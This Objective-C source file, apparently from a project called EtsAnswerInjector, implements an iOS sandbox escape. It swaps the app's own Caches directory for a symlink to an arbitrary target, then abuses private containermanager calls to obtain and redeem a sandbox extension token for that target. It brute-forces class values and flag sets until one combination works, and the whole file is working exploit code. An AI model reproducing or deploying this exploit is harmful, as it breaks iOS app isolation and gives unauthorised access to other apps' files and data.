//
//  worse_query_self.m
//  EtsAnswerInjector
//
//  兼容 worse_query 的做法，但把「App Group 容器」换成「自己的 app 容器」：
//
//    <self>/Library/Caches  →  symlink(target)
//    container_query(class = 1..9, identifiers = <self bundle id>, part = 3)
//        → containermanagerd 解析 symlink，落到 target
//        → container_copy_sandbox_token() 签发的是 target 的 extension
//
//  part 3 = Library/Caches，正好是我们换掉的那一层；class 值在不同 iOS 版本上
//  不一定相同，所以遍历 1..9，两种 identifier setter 都试。
//

#import "worse_query_self.h"
#include <dlfcn.h>
#include <stdlib.h>
#include <xpc/xpc.h>

typedef void *(*cq_create_fn)(void);
typedef void (*cq_set_class_fn)(void *, uint64_t);
typedef void (*cq_set_identifiers_fn)(void *, xpc_object_t);
typedef void (*cq_set_group_identifiers_fn)(void *, xpc_object_t);
typedef void (*cq_set_flags_fn)(void *, uint64_t);
typedef void (*cq_set_part_fn)(void *, uint64_t);
typedef void *(*cq_get_single_result_fn)(void *);
typedef void (*cq_free_fn)(void *);
typedef char *(*cq_copy_token_fn)(void *);
typedef int64_t (*sandbox_consume_fn)(const char *);

static NSString *self_caches_path(void) {
    NSArray<NSString *> *dirs = NSSearchPathForDirectoriesInDomains(NSCachesDirectory, NSUserDomainMask, YES);
    return dirs.firstObject;
}

static NSString *self_identifier(void) {
    NSString *bundleID = [[NSBundle mainBundle] bundleIdentifier];
    return bundleID.length ? bundleID : @"com.ets.injector";
}

/// 把 <self>/Library/Caches 换成指向 target 的 symlink，返回原目录备份路径（可能为 nil）。
static NSString *swap_caches_to_symlink(NSString *target) {
    NSString *caches = self_caches_path();
    if (caches.length == 0) return nil;
    NSFileManager *fm = [NSFileManager defaultManager];

    NSString *backup = [caches stringByAppendingString:@".wqbackup"];
    [fm removeItemAtPath:backup error:nil];
    BOOL isDir = NO;
    if ([fm fileExistsAtPath:caches isDirectory:&isDir]) {
        if (![fm moveItemAtPath:caches toPath:backup error:nil]) return nil;
    }
    if (![fm createSymbolicLinkAtPath:caches withDestinationPath:target error:nil]) {
        if ([fm fileExistsAtPath:backup]) [fm moveItemAtPath:backup toPath:caches error:nil];
        return nil;
    }
    return backup.length ? backup : @"";
}

static void restore_caches(NSString *backup) {
    NSString *caches = self_caches_path();
    if (caches.length == 0) return;
    NSFileManager *fm = [NSFileManager defaultManager];
    [fm removeItemAtPath:caches error:nil];
    if (backup.length > 0) {
        [fm moveItemAtPath:backup toPath:caches error:nil];
    } else {
        [fm createDirectoryAtPath:caches withIntermediateDirectories:YES attributes:nil error:nil];
    }
}

int64_t worse_query_self(NSString *target,
                         int *outClass,
                         bool *outGroupSetter,
                         bool *outAltFlags,
                         NSString **outDetail) {
    if (outClass) *outClass = 0;
    if (outGroupSetter) *outGroupSetter = false;
    if (outAltFlags) *outAltFlags = false;
    if (outDetail) *outDetail = nil;

    if (target.length == 0) {
        if (outDetail) *outDetail = @"target 为空";
        return -255;
    }

    void *mgr = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!mgr) {
        if (outDetail) *outDetail = @"libsystem_containermanager.dylib 打不开（系统版本不支持）";
        return -2;
    }

    cq_create_fn q_create = (cq_create_fn)dlsym(mgr, "container_query_create");
    cq_set_class_fn q_class = (cq_set_class_fn)dlsym(mgr, "container_query_set_class");
    cq_set_identifiers_fn q_ids = (cq_set_identifiers_fn)dlsym(mgr, "container_query_set_identifiers");
    cq_set_group_identifiers_fn q_gids = (cq_set_group_identifiers_fn)dlsym(mgr, "container_query_set_group_identifiers");
    cq_set_flags_fn q_flags = (cq_set_flags_fn)dlsym(mgr, "container_query_operation_set_flags");
    cq_set_part_fn q_part = (cq_set_part_fn)dlsym(mgr, "container_query_operation_set_part");
    cq_get_single_result_fn q_result = (cq_get_single_result_fn)dlsym(mgr, "container_query_get_single_result");
    cq_free_fn q_free = (cq_free_fn)dlsym(mgr, "container_query_free");
    cq_copy_token_fn q_token = (cq_copy_token_fn)dlsym(mgr, "container_copy_sandbox_token");
    sandbox_consume_fn consume = (sandbox_consume_fn)dlsym(RTLD_DEFAULT, "sandbox_extension_consume");

    if (!q_create || !q_class || !q_flags || !q_part || !q_result || !q_free || !q_token || !consume) {
        dlclose(mgr);
        if (outDetail) *outDetail = @"containermanager 符号缺失";
        return -2;
    }

    NSString *identifier = self_identifier();
    uint64_t flagSets[2] = { 0x0000000800000000ULL, 0x0000008000000000ULL };
    int lastCode = -5;
    NSMutableArray<NSString *> *tried = [NSMutableArray array];

    for (int alt = 0; alt < 2; alt++) {
        for (uint64_t cls = 1; cls <= 9; cls++) {
            for (int groupSetter = 1; groupSetter >= 0; groupSetter--) {
                if (groupSetter && !q_gids) continue;
                if (!groupSetter && !q_ids) continue;

                NSString *backup = swap_caches_to_symlink(target);
                if (!backup) {
                    [tried addObject:@"symlink 失败"];
                    lastCode = -4;
                    continue;
                }

                void *q = q_create();
                if (!q) {
                    restore_caches(backup);
                    lastCode = -3;
                    continue;
                }
                q_class(q, cls);
                // group 版上游用的是 xpc_string；普通 identifiers 接口按文档吃数组，
                // 两种都建好，按 setter 取用。
                xpc_object_t idsString = xpc_string_create(identifier.UTF8String);
                xpc_object_t idsArray = xpc_array_create(NULL, 0);
                xpc_array_append_value(idsArray, xpc_string_create(identifier.UTF8String));
                if (groupSetter) q_gids(q, idsString); else q_ids(q, idsArray);
                q_part(q, 3);
                q_flags(q, flagSets[alt]);

                void *result = q_result(q);
                if (!result) {
                    q_free(q);
                    xpc_release(idsString);
                    xpc_release(idsArray);
                    restore_caches(backup);
                    [tried addObject:[NSString stringWithFormat:@"c%llu/%s/alt%d:nil", cls, groupSetter ? "g" : "i", alt]];
                    continue;
                }
                char *token = q_token(result);
                if (!token) {
                    q_free(q);
                    xpc_release(idsString);
                    xpc_release(idsArray);
                    restore_caches(backup);
                    [tried addObject:[NSString stringWithFormat:@"c%llu/%s/alt%d:notoken", cls, groupSetter ? "g" : "i", alt]];
                    continue;
                }

                int64_t handle = consume(token);
                q_free(q);
                xpc_release(idsString);
                xpc_release(idsArray);
                free(token);
                restore_caches(backup);

                if (handle >= 0) {
                    if (outClass) *outClass = (int)cls;
                    if (outGroupSetter) *outGroupSetter = groupSetter != 0;
                    if (outAltFlags) *outAltFlags = alt != 0;
                    dlclose(mgr);
                    return handle;
                }
                lastCode = (int)handle;
                [tried addObject:[NSString stringWithFormat:@"c%llu/%s/alt%d:%lld", cls, groupSetter ? "g" : "i", alt, handle]];
            }
        }
    }

    dlclose(mgr);
    if (outDetail) {
        NSString *tail = tried.count > 6 ? [[tried subarrayWithRange:NSMakeRange(tried.count - 6, 6)] componentsJoinedByString:@","] : [tried componentsJoinedByString:@","];
        *outDetail = [NSString stringWithFormat:@"自身容器全部组合失败（最后 %d）：%@", lastCode, tail];
    }
    return lastCode;
}
